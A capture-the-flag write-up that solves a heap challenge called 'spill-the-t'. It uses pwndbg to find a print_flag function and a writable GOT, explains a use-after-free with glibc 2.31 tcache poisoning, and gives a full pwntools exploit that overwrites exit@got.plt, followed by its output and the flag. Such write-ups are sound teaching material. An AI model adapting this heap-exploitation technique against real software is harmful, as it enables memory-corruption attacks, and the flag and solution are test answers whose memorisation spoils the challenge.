# Solution

We're given an executable, a `libc.so.6` file and an `ld-2.31.so` file. We can run
```
patchelf --set-interpreter ${PWD}/ld-2.31.so --set-rpath ${PWD} vuln
```
to make sure the binary uses the supplied libraries. Now let's have a peek with `pwndbg`.
```
justjay@jvm-intel:~/Documents/disorientation/spill-the-t/ctf$ gdb vuln
pwndbg> info functions
All defined functions:

Non-debugging symbols:
0x0000000000401000  _init
0x0000000000401030  free@plt
[...]
0x00000000004011d0  frame_dummy
0x00000000004011d2  exit_tea
0x00000000004011ec  hear_tea
0x0000000000401266  spill_tea
0x0000000000401353  update_tea
0x0000000000401464  remove_tea
0x0000000000401546  disable_buffering
0x0000000000401589  main
0x0000000000401654  print_flag				<--- Looks important...
0x00000000004016c0  __libc_csu_init
0x0000000000401720  __libc_csu_fini
0x0000000000401724  _fini
pwndbg>
```
Lets note down `0x401654` as the address of this `print_flag` function. Disassembling the function using your tool of choice will show that `print_flag` reads the flag from `flag.txt` and prints it out.

Either by playing around with the program, or analysing the binary in something like Ghidra, we can see that there is a use-after-free in this code - `tea_t`'s are freed but never discarded. The `libc` provided is on version `2.31`, which is vulnerable to t-cache poisoning. This applies in our scenario because both `tea_t` and the 48-byte message buffers will be added to t-cache bins when they are freed. This [repo](https://github.com/shellphish/how2heap/blob/master/glibc_2.31/tcache_poisoning.c) has some concise explanations of t-cache poisoning, and there are many other resources online that dive deeper into t-cache poisoning/other heap attacks.

The plan of attack will be:
1. Allocate two `tea`'s.
2. 'Delete' both of these `tea`'s, freeing both (but note that we can still update them despite them not being listed by the program!). At this point, the message buffers in each `tea` will be added to the `0x40`-size t-cache bin.
	> The memory chunks in t-cache bins are managed as a linked list! One of our chunks will have the address of the other written to it.

3. Update the second `tea` we freed. Whatever we update it with will overwrite the pointer to the next t-cache bin memory chunk.
4. Allocate a `tea`. This will take the space of the first `tea` we freed, and grab the address we just overwrote as the next location to allocate.
5. Allocate another `tea`. This will be allocated wherever we specified in step 3, so we have arbitrary write in the binary! As relro is disabled, we can go ahead and overwrite `exit@got.plt` (address `0x403988`) to point to `print_flag` instead. Then, when we choose to exit the program, we will instead call `print_flag`.

```
justjay@jvm-intel:~/Documents/disorientation/spill-the-t/ctf$ gdb vuln
pwndbg> r
Starting program: /home/justjay/Documents/disorientation/spill-the-t/ctf/vuln
>>===========================================================<<
|| ___              _    _       _    _                _____ ||
||(  _`\         _ (_ ) (_ )    ( )_ ( )              (_   _)||
||| (_(_) _ _   (_) | |  | |    | ,_)| |__     __       | |  ||
||`\__ \ ( '_`\ | | | |  | |    | |  |  _ `\ /'__`\     | |  ||
||( )_) || (_) )| | | |  | |    | |_ | | | |(  ___/     | |  ||
||`\____)| ,__/'(_)(___)(___)   `\__)(_) (_)`\____)     (_)  ||
||       | |                                                 ||
||       (_)                                                 ||
>>===========================================================<<
                  For all your gossiping needs

Options:
  1: Exit
  2: Hear tea
  3: Spill tea
  4: Update tea
  5: Remove tea
> ^C
Program received signal SIGINT, Interrupt.
0x00007ffff7ee147e in read () from /home/justjay/Documents/disorientation/spill-the-t/challenge/../ctf/libc.so.6
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
[...]
pwndbg> got
Filtering out read-only entries (display them with -r or --show-readonly)

State of the GOT of /home/justjay/Documents/disorientation/spill-the-t/ctf/vuln:
GOT protection: No RELRO | Found 14 GOT entries passing the filter
[0x403908] __libc_start_main@GLIBC_2.2.5 -> 0x7ffff7e19c90 (__libc_start_main) ◂— push r15
[0x403910] __gmon_start__ -> 0
[0x403930] free@GLIBC_2.2.5 -> 0x401036 (free@plt+6) ◂— push 0 /* 'h' */
[...]
[0x403980] __isoc99_scanf@GLIBC_2.7 -> 0x4010d6 (__isoc99_scanf@plt+6) ◂— push 0xa /* 'h\n' */
[0x403988] exit@GLIBC_2.2.5 -> 0x4010e6 (exit@plt+6) ◂— push 0xb /* 'h\x0b' */
```

One thing to note is that we need to be careful not to mess up the binary too much. I sent only the minimal number of bytes needed to change the GOT address to what we want to be on the safe side.

```py
from pwn import *

def spill_tea(msg: bytes):
    r.recvuntil(b"> ")
    r.sendline(b"3")
    r.recvuntil(b"(max 47 chars)\n")
    r.sendline(msg)

def remove_tea(idx: bytes):
    r.recvuntil(b"> ")
    r.sendline(b"5")
    r.recvuntil(b"Tea index: ")
    r.sendline(idx)

def update_tea(idx: bytes, msg: bytes):
    r.recvuntil(b"> ")
    r.sendline(b"4")
    r.recvuntil(b"Tea index: ")
    r.sendline(idx)
    r.recvuntil(b"plz:\n")
    r.sendline(msg)

def exit_tea():
    r.recvuntil(b"> ")
    r.sendline(b"1")

EXIT_GOT = 0x403988
PRINT_FLAG = 0x401654

r = remote("localhost", 1337)
# Create two teas
spill_tea(b"a")
spill_tea(b"b")
# Free them!
remove_tea(b"1")
remove_tea(b"0")
# Overwrite fd ptr
update_tea(b"0", p64(EXIT_GOT)[:3])
# Get control of malloc return value
spill_tea(b"c")
# Write print_flag to exit@got.plt
spill_tea(p64(PRINT_FLAG)[:3])
# Exit (print_flag)
exit_tea()
# Profit :)
r.interactive()
```

```
justjay@jvm-intel:~/Documents/disorientation/spill-the-t/ctf$ python3 solve.py
[+] Opening connection to localhost on port 1337: Done
[*] Switching to interactive mode
Thx for the scoop
disorientation{Ch3ck_l1nKtr3e_1n_bi0}
Tea gathered so far:
(Tea #0) Did you know... c!
(Tea #1) Did you know... T\x16!

[*] Got EOF while reading in interactive
$
[*] Interrupted
[*] Closed connection to localhost port 1337
```

The flag is `disorientation{Ch3ck_l1nKtr3e_1n_bi0}`!
